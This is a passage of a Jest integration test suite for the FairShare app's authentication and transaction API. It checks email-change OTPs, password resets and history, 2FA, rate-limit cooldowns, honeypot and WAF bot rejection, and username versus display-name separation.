      expect(p2SendReset.status).toBe(200);
      const p2ResetOtp = await fetchTestOtp(subUser2.email, p2SendReset.body?.code);
      expect(p2ResetOtp).toBeTruthy();

      const p2ResetNewPass = 'P2ResetPass123!Str0ng';
      const p2DoReset = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: subUser2.email,
        otp: p2ResetOtp,
        newPassword: p2ResetNewPass,
        confirmPassword: p2ResetNewPass,
      });
      expect(p2DoReset.status).toBe(200);
      const p2OldPassAfterReset = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: `reg_from_sub_${pSuffix}`,
        password: regSubOldNewPass,
      });
      expect(p2OldPassAfterReset.status).toBe(401);
      const p2NewPassAfterReset = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: `reg_from_sub_${pSuffix}`,
        password: p2ResetNewPass,
      });
      expect(p2NewPassAfterReset.status).toBe(200);

      // Online Financial Transaction for Permutation 2 target account
      await ensureFriends({ id: p2RegUserId, username: `reg_from_sub_${pSuffix}` }, testUserA);
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: p2RegUserId,
        mode: 'ONLINE',
        walletCash: 500000,
        currency: 'USD',
      });
      const p2TxId = `p2_jest_tx_${pTs}`;
      const p2CreateTx = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: p2RegUserId,
          senderUsername: `reg_from_sub_${pSuffix}`,
          senderName: 'Perm 2 Beneficiary',
          targetUsername: testUserA.username,
          transaction: {
            id: p2TxId,
            originalAmount: 80,
            signedAmount: 80,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Permutation 2 jest transaction',
          },
        });
      expect(p2CreateTx.status).toBe(200);
      const p2ConfTx = await request(server).post('/api/transactions/respond-online').send({
        responderUsername: testUserA.username,
        senderUsername: `reg_from_sub_${pSuffix}`,
        actionType: 'CONFIRM',
        transactionId: p2TxId,
        amount: 80,
        currency: 'USD',
      });
      expect(p2ConfTx.status).toBe(200);
      expect(p2ConfTx.body.finalStatus).toBe('CONFIRMED');

      // =========================================================================
      // PERMUTATION 3: Account created from ACCOUNTS LIST changes email -> old email used in ANOTHER ACCOUNTS LIST
      // =========================================================================
      const subUser3A = {
        id: `acc_sub_perm3a_${pTs}`,
        name: 'Sub Perm 3A',
        username: `sub_perm3a_${pSuffix}`,
        email: `perm3.old.${pTs}@fairshare-test.org`,
        password: 'Password123!',
        passwordHash: 'Password123!',
        mode: 'ONLINE' as const,
      };
      await request(server).post('/api/sync/accounts').send({
        userId: `owner_perm3a_${pTs}`,
        accounts: [subUser3A],
      });

      await request(server).post('/api/test/reset');
      const newEmail3 = `perm3.new.${pTs}@fairshare-test.org`;
      const chgReq3 = await request(server).post('/api/auth/send-email-change-otp').send({
        userId: subUser3A.id,
        currentEmail: subUser3A.email,
        newEmail: newEmail3,
        isUnverified: true,
      });
      expect(chgReq3.body.success).toBe(true);
      const otp3 = await fetchTestOtp(newEmail3, chgReq3.body?.code);
      const conf3 = await request(server).post('/api/auth/verify-email-change').send({
        userId: subUser3A.id,
        oldEmail: subUser3A.email,
        newEmail: newEmail3,
        otp: otp3,
      });
      expect(conf3.body.success).toBe(true);

      // Reused in another sub-account for owner 3B
      const subUser3B = {
        id: `acc_sub_perm3b_${pTs}`,
        name: 'Sub Perm 3B',
        username: `sub_perm3b_${pSuffix}`,
        email: subUser3A.email, // Freed email!
        password: 'Password123!',
        passwordHash: 'Password123!',
        mode: 'ONLINE' as const,
      };
      const sync3B = await request(server).post('/api/sync/accounts').send({
        userId: `owner_perm3b_${pTs}`,
        accounts: [subUser3B],
      });
      expect(sync3B.status).toBe(200);
      expect(sync3B.body.success).toBe(true);

      // Login subUser3B with username & reused email
      const sub3BLoginU = await request(server).post('/api/auth/login').send({
        identifier: subUser3B.username,
        password: subUser3B.password,
      });
      expect(sub3BLoginU.status).toBe(200);
      const sub3BLoginE = await request(server).post('/api/auth/login').send({
        identifier: subUser3B.email,
        password: subUser3B.password,
      });
      expect(sub3BLoginE.status).toBe(200);

      // Password change for subUser3B
      const sub3BNewPass = 'PassSub3B!Str0ng';
      const sub3BChg = await request(server).post('/api/auth/change-password').send({
        userId: subUser3B.id,
        username: subUser3B.username,
        oldPassword: subUser3B.password,
        newPassword: sub3BNewPass,
        confirmPassword: sub3BNewPass,
      });
      expect(sub3BChg.status).toBe(200);
      const sub3BLoginNew = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subUser3B.username,
        password: sub3BNewPass,
      });
      expect(sub3BLoginNew.status).toBe(200);

      // Additional comprehensive checks for Permutation 3
      const p3CaseLogin = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subUser3B.username,
        password: sub3BNewPass.toLowerCase(),
      });
      expect(p3CaseLogin.status).toBe(401);

      const p3Hp = await request(server).post('/api/auth/change-password').send({
        userId: subUser3B.id,
        username: subUser3B.username,
        oldPassword: sub3BNewPass,
        newPassword: 'Another#Pass123',
        confirmPassword: 'Another#Pass123',
        fax_number: 'bot-trap-value',
      });
      expect(p3Hp.status).toBe(403);
      expect(p3Hp.body.isBot).toBe(true);

      // Email verification OTP lifecycle for Permutation 3 target account
      await request(server).post('/api/test/reset');
      const p3SendVerif = await request(server).post('/api/auth/send-verification-otp').send({
        email: subUser3B.email,
        userId: subUser3B.id,
        username: subUser3B.username,
      });
      expect(p3SendVerif.status).toBe(200);
      const p3VerifOtp = await fetchTestOtp(subUser3B.email, p3SendVerif.body?.code);
      const p3DoVerif = await request(server).post('/api/auth/confirm-verify-email-otp').send({
        email: subUser3B.email,
        userId: subUser3B.id,
        otp: p3VerifOtp,
      });
      expect(p3DoVerif.status).toBe(200);

      // Forgot Password OTP reset lifecycle for Permutation 3 target account (now verified)
      await request(server).post('/api/test/reset');
      const p3SendReset = await request(server).post('/api/auth/send-reset-otp').send({
        email: subUser3B.email,
      });
      expect(p3SendReset.status).toBe(200);
      const p3ResetOtp = await fetchTestOtp(subUser3B.email, p3SendReset.body?.code);
      expect(p3ResetOtp).toBeTruthy();

      const p3ResetNewPass = 'P3ResetPass123!Str0ng';
      const p3DoReset = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: subUser3B.email,
        otp: p3ResetOtp,
        newPassword: p3ResetNewPass,
        confirmPassword: p3ResetNewPass,
      });
      expect(p3DoReset.status).toBe(200);
      const p3OldPassAfterReset = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subUser3B.username,
        password: sub3BNewPass,
      });
      expect(p3OldPassAfterReset.status).toBe(401);
      const p3NewPassAfterReset = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subUser3B.username,
        password: p3ResetNewPass,
      });
      expect(p3NewPassAfterReset.status).toBe(200);

      // Online Financial Transaction for Permutation 3 target account
      await ensureFriends(subUser3B, testUserA);
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: subUser3B.id,
        accountId: subUser3B.id,
        mode: 'ONLINE',
        walletCash: 500000,
        currency: 'USD',
      });
      const p3TxId = `p3_jest_tx_${pTs}`;
      const p3CreateTx = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: subUser3B.id,
          senderUsername: subUser3B.username,
          senderName: subUser3B.name,
          targetUsername: testUserA.username,
          transaction: {
            id: p3TxId,
            originalAmount: 90,
            signedAmount: 90,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Permutation 3 jest transaction',
          },
        });
      expect(p3CreateTx.status).toBe(200);
      const p3ConfTx = await request(server).post('/api/transactions/respond-online').send({
        responderUsername: testUserA.username,
        senderUsername: subUser3B.username,
        actionType: 'CONFIRM',
        transactionId: p3TxId,
        amount: 90,
        currency: 'USD',
      });
      expect(p3ConfTx.status).toBe(200);
      expect(p3ConfTx.body.finalStatus).toBe('CONFIRMED');

      // =========================================================================
      // PERMUTATION 4: Account created from NEW REGISTRATION changes email -> old email used in ANOTHER NEW REGISTRATION
      // =========================================================================
      const regUser4A = {
        username: `perm4_reg_${pSuffix}`,
        email: `perm4.old.${pTs}@fairshare-test.org`,
        password: 'Password123!',
        name: 'Perm4 User',
      };
      const r4 = await request(server).post('/api/auth/register-init').send(regUser4A);
      expect(r4.body.success).toBe(true);
      const reg4Id = r4.body.user.id;

      await request(server).post('/api/test/reset');
      const newEmail4 = `perm4.new.${pTs}@fairshare-test.org`;
      const chgReq4 = await request(server).post('/api/auth/send-email-change-otp').send({
        userId: reg4Id,
        currentEmail: regUser4A.email,
        newEmail: newEmail4,
        isUnverified: true,
      });
      expect(chgReq4.body.success).toBe(true);
      const otp4 = await fetchTestOtp(newEmail4, chgReq4.body?.code);
      const conf4 = await request(server).post('/api/auth/verify-email-change').send({
        userId: reg4Id,
        oldEmail: regUser4A.email,
        newEmail: newEmail4,
        otp: otp4,
      });
      expect(conf4.body.success).toBe(true);

      // Reused in another brand new registration
      const regUser4B = await request(server).post('/api/auth/register-init').send({
        username: `perm4_ben_${pSuffix}`,
        email: regUser4A.email, // Freed email!
        password: 'Password123!',
        name: 'Perm4 Beneficiary',
      });
      expect([200, 201]).toContain(regUser4B.status);
      expect(regUser4B.body.success).toBe(true);
      const p4RegUserId = regUser4B.body.user.id;

      // Login regUser4B with username & reused email
      const reg4BLoginU = await request(server).post('/api/auth/login').send({
        identifier: `perm4_ben_${pSuffix}`,
        password: 'Password123!',
      });
      expect(reg4BLoginU.status).toBe(200);
      const reg4BLoginE = await request(server).post('/api/auth/login').send({
        identifier: regUser4A.email,
        password: 'Password123!',
      });
      expect(reg4BLoginE.status).toBe(200);

      // Password change for regUser4B
      const reg4BNewPass = 'Perm4BenNewPass123!';
      const reg4BChg = await request(server).post('/api/auth/change-password').send({
        userId: p4RegUserId,
        username: `perm4_ben_${pSuffix}`,
        oldPassword: 'Password123!',
        newPassword: reg4BNewPass,
        confirmPassword: reg4BNewPass,
      });
      expect(reg4BChg.status).toBe(200);

      // Verify old password before change fails (HTTP 401)
      const reg4BLoginOld = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: `perm4_ben_${pSuffix}`,
        password: 'Password123!',
      });
      expect(reg4BLoginOld.status).toBe(401);

      // Verify login with new password succeeds via email (HTTP 200)
      const reg4BLoginNew = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: regUser4A.email,
        password: reg4BNewPass,
      });
      expect(reg4BLoginNew.status).toBe(200);

      // Verify login with new password succeeds via username (HTTP 200)
      const reg4BLoginNewU = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: `perm4_ben_${pSuffix}`,
        password: reg4BNewPass,
      });
      expect(reg4BLoginNewU.status).toBe(200);

      // Additional comprehensive checks for Permutation 4
      const p4CaseLogin = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: `perm4_ben_${pSuffix}`,
        password: reg4BNewPass.toLowerCase(),
      });
      expect(p4CaseLogin.status).toBe(401);

      const p4Hp = await request(server).post('/api/auth/change-password').send({
        userId: p4RegUserId,
        username: `perm4_ben_${pSuffix}`,
        oldPassword: reg4BNewPass,
        newPassword: 'Another#Pass123',
        confirmPassword: 'Another#Pass123',
        fax_number: 'bot-trap-value',
      });
      expect(p4Hp.status).toBe(403);
      expect(p4Hp.body.isBot).toBe(true);

      // Email verification OTP lifecycle for Permutation 4 target account
      await request(server).post('/api/test/reset');
      const p4SendVerif = await request(server).post('/api/auth/send-verification-otp').send({
        email: regUser4A.email,
        userId: p4RegUserId,
        username: `perm4_ben_${pSuffix}`,
      });
      expect(p4SendVerif.status).toBe(200);
      const p4VerifOtp = await fetchTestOtp(regUser4A.email, p4SendVerif.body?.code);
      const p4DoVerif = await request(server).post('/api/auth/confirm-verify-email-otp').send({
        email: regUser4A.email,
        userId: p4RegUserId,
        otp: p4VerifOtp,
      });
      expect(p4DoVerif.status).toBe(200);

      // Forgot Password OTP reset lifecycle for Permutation 4 target account (now verified)
      await request(server).post('/api/test/reset');
      const p4SendReset = await request(server).post('/api/auth/send-reset-otp').send({
        email: regUser4A.email,
      });
      expect(p4SendReset.status).toBe(200);
      const p4ResetOtp = await fetchTestOtp(regUser4A.email, p4SendReset.body?.code);
      expect(p4ResetOtp).toBeTruthy();

      const p4ResetNewPass = 'P4ResetPass123!Str0ng';
      const p4DoReset = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: regUser4A.email,
        otp: p4ResetOtp,
        newPassword: p4ResetNewPass,
        confirmPassword: p4ResetNewPass,
      });
      expect(p4DoReset.status).toBe(200);
      const p4OldPassAfterReset = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: `perm4_ben_${pSuffix}`,
        password: reg4BNewPass,
      });
      expect(p4OldPassAfterReset.status).toBe(401);
      const p4NewPassAfterReset = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: `perm4_ben_${pSuffix}`,
        password: p4ResetNewPass,
      });
      expect(p4NewPassAfterReset.status).toBe(200);

      // Online Financial Transaction for Permutation 4 target account
      await ensureFriends({ id: p4RegUserId, username: `perm4_ben_${pSuffix}` }, testUserA);
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: p4RegUserId,
        mode: 'ONLINE',
        walletCash: 500000,
        currency: 'USD',
      });
      const p4TxId = `p4_jest_tx_${pTs}`;
      const p4CreateTx = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: p4RegUserId,
          senderUsername: `perm4_ben_${pSuffix}`,
          senderName: 'Perm 4 Beneficiary',
          targetUsername: testUserA.username,
          transaction: {
            id: p4TxId,
            originalAmount: 60,
            signedAmount: 60,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Permutation 4 jest transaction',
          },
        });
      expect(p4CreateTx.status).toBe(200);
      const p4ConfTx = await request(server).post('/api/transactions/respond-online').send({
        responderUsername: testUserA.username,
        senderUsername: `perm4_ben_${pSuffix}`,
        actionType: 'CONFIRM',
        transactionId: p4TxId,
        amount: 60,
        currency: 'USD',
      });
      expect(p4ConfTx.status).toBe(200);
      expect(p4ConfTx.body.finalStatus).toBe('CONFIRMED');
    });

    // 13. Rate Limiting 60s Cooldown on Sub-Account OTP Endpoints
    it('enforces 60-second cooldown rate limiting on sub-account OTP endpoints and blocks bypass attempts via uppercase/plus alias', async () => {
      const cdSubEmail = `sub_cd_${subTs}@gmail.com`;
      const cdSubUser = {
        id: `acc_sub_cd_${subTs}`,
        name: 'Cooldown Sub User',
        username: `sub_cd_${subTs}`,
        email: cdSubEmail,
        password: 'Password123!',
        passwordHash: 'Password123!',
        mode: 'ONLINE' as const,
      };
      await request(server).post('/api/sync/accounts').send({
        userId: `owner_cd_${subTs}`,
        accounts: [cdSubUser],
      });

      // 1st OTP Request (allowed)
      const res1 = await request(server).post('/api/auth/send-verification-otp').send({
        email: cdSubEmail,
        userId: cdSubUser.id,
      });
      expect(res1.body.success).toBe(true);

      // Immediate 2nd OTP Request (blocked by 60s cooldown)
      const res2 = await request(server).post('/api/auth/send-verification-otp').send({
        email: cdSubEmail,
        userId: cdSubUser.id,
      });
      expect(res2.body.success).toBe(false);
      expect(res2.body.remainingSeconds).toBeGreaterThan(0);

      // Attempt to bypass by altering casing or adding plus alias
      const bypassAttempt = `SUB_CD_${subTs}+bypass@GMAIL.COM`;
      const res3 = await request(server).post('/api/auth/send-verification-otp').send({
        email: bypassAttempt,
        userId: cdSubUser.id,
      });
      expect(res3.body.success).toBe(false);
      expect(res3.body.remainingSeconds).toBeGreaterThan(0);
    });

    // 14. Sub-Account Input & Credential Validation
    it('strictly rejects weak passwords and disposable emails during sub-account operations', async () => {
      // Disposable email rejected on sub-account email change
      const dispSub = await request(server).post('/api/auth/send-email-change-otp').send({
        userId: subAccountUser.id,
        currentEmail: subAccountUser.email,
        newEmail: 'spammer@tempmail.com',
      });
      expect(dispSub.status).toBe(400);
      expect(dispSub.body.success).toBe(false);

      // Weak password rejected on sub-account password change
      const weakPass = await request(server).post('/api/auth/change-password').send({
        userId: subAccountUser.id,
        username: subAccountUser.username,
        oldPassword: 'Reset#SubPass2026!Str0ng',
        newPassword: '123',
        confirmPassword: '123',
      });
      expect(weakPass.status).toBe(400);
      expect(weakPass.body.success).toBe(false);
    });

    // 15. Sub-Account Privilege Stripping (WAF HTTP 403 Bot Rejection)
    it('strictly blocks sub-account operations when authorized test privileges are stripped (WAF HTTP 403 Bot Rejection)', async () => {
      const strippedHeaders = {
        'x-fairshare-live-bot': '',
        'x-fairshare-test': '',
        'User-Agent': 'UnauthorizedAutomatedBot/1.0 (Scraper)',
      };

      // Sub-account login stripped (using current password so only WAF 403 can pass)
      const unauthLogin = await request(server).post('/api/auth/login').set(strippedHeaders).send({
        identifier: subAccountUser.username,
        password: subAccountUser.password,
      });
      expect(unauthLogin.status).toBe(403);
      expect(unauthLogin.body.success).toBe(false);
      expect(unauthLogin.body.isBot).toBe(true);

      // Sub-account email change stripped
      const unauthEmail = await request(server).post('/api/auth/send-email-change-otp').set(strippedHeaders).send({
        userId: subAccountUser.id,
        currentEmail: subAccountUser.email,
        newEmail: `hacked_sub_${subTs}@example.com`,
      });
      expect(unauthEmail.status).toBe(403);
      expect(unauthEmail.body.success).toBe(false);
      expect(unauthEmail.body.isBot).toBe(true);
    });

    // 16. In-App Anti-Bot Challenge for Sub-Account
    it('solves in-app anti-bot security challenge for sub-account and rejects challenge replay', async () => {
      const botChRes = await request(server).get('/api/auth/bot-challenge');
      expect(botChRes.status).toBe(200);
      expect(botChRes.body.challengeId).toBeTruthy();

      const chPrompt = botChRes.body?.prompt;
      expect(typeof chPrompt).toBe('string');
      expect(chPrompt).toContain('+');

      const [p1, p2] = chPrompt.split('+').map((s: string) => Number(s.trim()));
      const expectedAns = p1 + p2;
      expect(Number.isFinite(expectedAns)).toBe(true);

      // Wrong answer must be rejected before valid attempt
      const chWrongRes = await request(server).post('/api/auth/verify-bot-challenge').send({
        challengeId: botChRes.body.challengeId,
        answer: expectedAns + 999,
      });
      expect(chWrongRes.status).toBe(400);

      // Fresh challenge for valid solve + replay rejection
      const botChRes2 = await request(server).get('/api/auth/bot-challenge');
      expect(botChRes2.status).toBe(200);
      const [q1, q2] = String(botChRes2.body.prompt).split('+').map((s: string) => Number(s.trim()));
      const ans2 = q1 + q2;

      const chVerifyRes = await request(server).post('/api/auth/verify-bot-challenge').send({
        challengeId: botChRes2.body.challengeId,
        answer: ans2,
      });
      expect(chVerifyRes.status).toBe(200);
      expect(chVerifyRes.body.verified).toBe(true);

      // Replay attempt on same challenge must fail
      const chReplayRes = await request(server).post('/api/auth/verify-bot-challenge').send({
        challengeId: botChRes2.body.challengeId,
        answer: ans2,
      });
      expect(chReplayRes.status).toBe(400);
    });
  });

  // =========================================================================
  // 18. Strict Separation & Zero-Confusion Between Display Names (name) and Usernames (username)
  // =========================================================================
  describe('18. Strict Separation & Zero-Confusion Between Display Names (name) and Usernames (username)', () => {
    const nameTs = Date.now();

    it('allows multiple accounts to share the exact same display name (name) while strictly requiring distinct usernames', async () => {
      const sfx = nameTs.toString().slice(-6);
      // User 1
      const res1 = await request(server).post('/api/auth/register-init').send({
        username: `nm_u1_${sfx}`,
        name: 'Shared Personal Name',
        email: `nm1_${nameTs}@fairshare-test.org`,
        password: 'Password123!',
      });
      expect([200, 201]).toContain(res1.status);
      expect(res1.body.success).toBe(true);

      // User 2: identical display name 'Shared Personal Name', but unique username
      const res2 = await request(server).post('/api/auth/register-init').send({
        username: `nm_u2_${sfx}`,
        name: 'Shared Personal Name',
        email: `nm2_${nameTs}@fairshare-test.org`,
        password: 'Password123!',
      });
      expect([200, 201]).toContain(res2.status);
      expect(res2.body.success).toBe(true);

      // User 3: duplicate username must be strictly rejected with 409
      const res3 = await request(server).post('/api/auth/register-init').send({
        username: `nm_u1_${sfx}`,
        name: 'Different Name',
        email: `nm3_${nameTs}@fairshare-test.org`,
        password: 'Password123!',
      });
      expect(res3.status).toBe(409);
    });

    it('strictly prevents display name from colliding with or hijacking another user username during login', async () => {
      const sfx = nameTs.toString().slice(-6);
      // User A has username 'h_alpha_...' and display name 'b_name_...'
      const userA = {
        username: `h_alpha_${sfx}`,
        name: `b_name_${sfx}`,
        email: `alpha_n_${nameTs}@fairshare-test.org`,
        password: 'Alpha#Password2026!Str0ng',
      };
      const regA = await request(server).post('/api/auth/register-init').send(userA);
      expect([200, 201]).toContain(regA.status);

      // User B has username 'b_name_...' (matching User A's display name)
      const userB = {
        username: `b_name_${sfx}`,
        name: 'Alexander Hamilton',
        email: `beta_n_${nameTs}@fairshare-test.org`,
        password: 'Beta#Password2026!Str0ng',
      };
      const regB = await request(server).post('/api/auth/register-init').send(userB);
      expect([200, 201]).toContain(regB.status);

      // When logging in with identifier 'b_name_...' and User B's password:
      // It MUST authenticate User B (matching username) and NEVER User A!
      const loginB = await request(server).post('/api/auth/login').send({
        identifier: userB.username,
        password: userB.password,
      });
      expect(loginB.status).toBe(200);
      expect(loginB.body.success).toBe(true);
      expect(loginB.body.user.username).toBe(userB.username);
      expect(loginB.body.user.email).toBe(userB.email);

      // Attempting to log in with User B's username using User A's password MUST fail with 401
      const loginCross = await request(server).post('/api/auth/login').send({
        identifier: userB.username,
        password: userA.password,
      });
      expect(loginCross.status).toBe(401);

      // User A logs in with their own username
      const loginA = await request(server).post('/api/auth/login').send({
        identifier: userA.username,
        password: userA.password,
      });
      expect(loginA.status).toBe(200);
      expect(loginA.body.success).toBe(true);
      expect(loginA.body.user.username).toBe(userA.username);
    });

    it('sub-accounts in Accounts List strictly preserve both display name and username without cross-contamination', async () => {
      const subUser = {
        id: `acc_sub_sep_${nameTs}`,
        name: 'Doctor Omar Al-Khatib',
        username: `omar_doc_${nameTs}`,
        email: `omar_${nameTs}@fairshare-test.org`,
        password: 'Live#SubOmar2026!',
        mode: 'ONLINE' as const,
      };

      const syncRes = await request(server).post('/api/sync/accounts').send({
        userId: `owner_omar_${nameTs}`,
        accounts: [subUser],
      });
      expect(syncRes.status).toBe(200);
      expect(syncRes.body.success).toBe(true);

      const loginSub = await request(server).post('/api/auth/login').send({
        identifier: subUser.username,
        password: subUser.password,
      });
      expect(loginSub.status).toBe(200);
      expect(loginSub.body.user.username).toBe(subUser.username);
      expect(loginSub.body.user.name).toBe(subUser.name);
    });
  });

  describe('19. The 4-Way Universal Verification Matrix (Every Feature Verified in All 4 Paradigms)', () => {
    const gridTs = Date.now();
    const gridSfx = gridTs.toString().slice(-6);

    it('WAY 1: executes full lifecycle, profile update, password change & reset, 2FA, vault backup, session & search on account created via New Registration', async () => {
      const regGridUser = {
        username: `jest_grid_reg_${gridSfx}`,
        name: 'Initial Reg Name',
        email: `jest_grid_reg_${gridTs}@fairshare-test.org`,
        password: 'Grid#RegPass2026!',
      };
      const regGridRes = await request(server).post('/api/auth/register-init').send(regGridUser);
      expect([200, 201]).toContain(regGridRes.status);
      const regGridId = regGridRes.body.user.id;

      // Profile Update (name vs username)
      const updRegProf = await request(server).post('/api/auth/update-profile').send({
        userId: regGridId,
        username: regGridUser.username,
        name: 'Updated Reg Display Name',
        phone: '+96170111222',
        age: 28,
        avatarColor: 'from-blue-500 to-indigo-600',
      });
      expect(updRegProf.status).toBe(200);
      expect(updRegProf.body.user.name).toBe('Updated Reg Display Name');
      expect(updRegProf.body.user.username).toBe(regGridUser.username);

      // Login via username and email
      const regGridLogU = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.username,
        password: regGridUser.password,
      });
      expect(regGridLogU.status).toBe(200);
      const regGridLogE = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.email,
        password: regGridUser.password,
      });
      expect(regGridLogE.status).toBe(200);

      // Suggestion 1: Direct Password Change (verify old password, login with new password)
      const wrongOldPassRes = await request(server).post('/api/auth/change-password').send({
        userId: regGridId,
        username: regGridUser.username,
        email: regGridUser.email,
        oldPassword: 'WrongOldPassword123!',
        newPassword: 'BrandNew#RegPass2026!',
        confirmPassword: 'BrandNew#RegPass2026!',
      });
      expect(wrongOldPassRes.status).toBe(401);

      const validPassRes = await request(server).post('/api/auth/change-password').send({
        userId: regGridId,
        username: regGridUser.username,
        email: regGridUser.email,
        oldPassword: regGridUser.password,
        newPassword: 'BrandNew#RegPass2026!',
        confirmPassword: 'BrandNew#RegPass2026!',
      });
      expect(validPassRes.status).toBe(200);
      expect(validPassRes.body.success).toBe(true);

      const failOldLogin = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.username,
        password: regGridUser.password,
      });
      expect(failOldLogin.status).toBe(401);

      const succNewLogin = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.username,
        password: 'BrandNew#RegPass2026!',
      });
      expect(succNewLogin.status).toBe(200);
      const regToken = succNewLogin.body.token;

      // Password History Guard: Reusing recent password (in last 3) is strictly rejected (HTTP 400)
      const reuseHistW1 = await request(server).post('/api/auth/change-password').send({
        userId: regGridId,
        username: regGridUser.username,
        email: regGridUser.email,
        oldPassword: 'BrandNew#RegPass2026!',
        newPassword: regGridUser.password, // Reusing previous password
        confirmPassword: regGridUser.password,
      });
      expect(reuseHistW1.status).toBe(400);
      expect(reuseHistW1.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // Suggestion 2: Password Reset via Email OTP
      const verOtp = await request(server).post('/api/auth/send-verification-otp').send({ email: regGridUser.email, userId: regGridId });
      const verCode = await fetchTestOtp(regGridUser.email, verOtp.body?.code);
      await request(server).post('/api/auth/confirm-verify-email-otp').send({ email: regGridUser.email, userId: regGridId, otp: verCode });

      await request(server).post('/api/test/reset');
      const resetOtpRes = await request(server).post('/api/auth/send-reset-otp').send({ email: regGridUser.email, userId: regGridId });
      expect(resetOtpRes.status).toBe(200);
      const resetCode = await fetchTestOtp(regGridUser.email, resetOtpRes.body?.code);
      expect(resetCode).toBeTruthy();

      const resetConfirmRes = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: regGridUser.email,
        userId: regGridId,
        otp: resetCode,
        newPassword: 'ResetDone#RegPass2026!',
        confirmPassword: 'ResetDone#RegPass2026!',
      });
      expect(resetConfirmRes.status).toBe(200);

      // Verify old password before reset is strictly rejected (HTTP 401)
      const failOldAfterResetW1 = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.username,
        password: 'BrandNew#RegPass2026!',
      });
      expect(failOldAfterResetW1.status).toBe(401);

      const loginAfterReset = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.username,
        password: 'ResetDone#RegPass2026!',
      });
      expect(loginAfterReset.status).toBe(200);

      // Password History Guard on Reset OTP: Reusing recent password is rejected (HTTP 400)
      await request(server).post('/api/test/reset');
      const rstHistOtpW1 = await request(server).post('/api/auth/send-reset-otp').send({ email: regGridUser.email, userId: regGridId });
      const rstHistCodeW1 = await fetchTestOtp(regGridUser.email, rstHistOtpW1.body?.code);
      const reuseResetHistW1 = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: regGridUser.email,
        userId: regGridId,
        otp: rstHistCodeW1,
        newPassword: 'BrandNew#RegPass2026!', // in last 3 history!
        confirmPassword: 'BrandNew#RegPass2026!',
      });
      expect(reuseResetHistW1.status).toBe(400);
      expect(reuseResetHistW1.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // Suggestion 3: 2FA / TOTP Lifecycle (Setup, Verify/Enable, Login Check, and Disable)
      const regTotp = await request(server).post('/api/auth/2fa/setup').set('x-bypass-cooldown', 'true').send({ userId: regGridId });
      expect(regTotp.status).toBe(200);
      expect(regTotp.body.secret).toBeTruthy();

      const badRegEnable = await request(server).post('/api/auth/2fa/enable').set('x-bypass-cooldown', 'true').send({
        userId: regGridId,
        secret: regTotp.body.secret,
        totpCode: '000000',
      });
      expect(badRegEnable.status).toBe(400);

      const regEnable2fa = await request(server).post('/api/auth/2fa/enable').set('x-bypass-cooldown', 'true').send({
        userId: regGridId,
        secret: regTotp.body.secret,
        totpCode: computeTestTotpCode(regTotp.body.secret, -1),
      });
      expect(regEnable2fa.status).toBe(200);
      expect(regEnable2fa.body.twoFactorEnabled).toBe(true);

      const regChallengeLogin = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.username,
        password: 'ResetDone#RegPass2026!',
      });
      expect(regChallengeLogin.body.requires2FA).toBe(true);

      const regBadTotpLogin = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.username,
        password: 'ResetDone#RegPass2026!',
        totpCode: '000000',
      });
      expect(regBadTotpLogin.status).toBe(401);

      const regGoodTotpLogin = await request(server).post('/api/auth/login').send({
        identifier: regGridUser.username,
        password: 'ResetDone#RegPass2026!',
        totpCode: computeTestTotpCode(regTotp.body.secret, 0),
      });
      expect(regGoodTotpLogin.status).toBe(200);
      expect(regGoodTotpLogin.body.success).toBe(true);

      const disable2fa = await request(server).post('/api/auth/2fa/disable').set('x-bypass-cooldown', 'true').send({
        userId: regGridId,
        password: 'ResetDone#RegPass2026!',
        totpCode: computeTestTotpCode(regTotp.body.secret, 1),
      });
      expect(disable2fa.status).toBe(200);
      expect(disable2fa.body.success).toBe(true);
      expect(disable2fa.body.twoFactorEnabled).toBe(false);

      // Suggestion 4: Cloud Vault Ledger Backup (/api/sync/backup)
      const backupRes = await request(server).post('/api/sync/backup').set('x-bypass-cooldown', 'true').send({
        userId: regGridId,
        mode: 'ONLINE',
        walletCash: 4500,
        currency: 'USD',
        contacts: [{ id: 'c1', name: 'Vendor A', netBalanceUSD: 100 }],
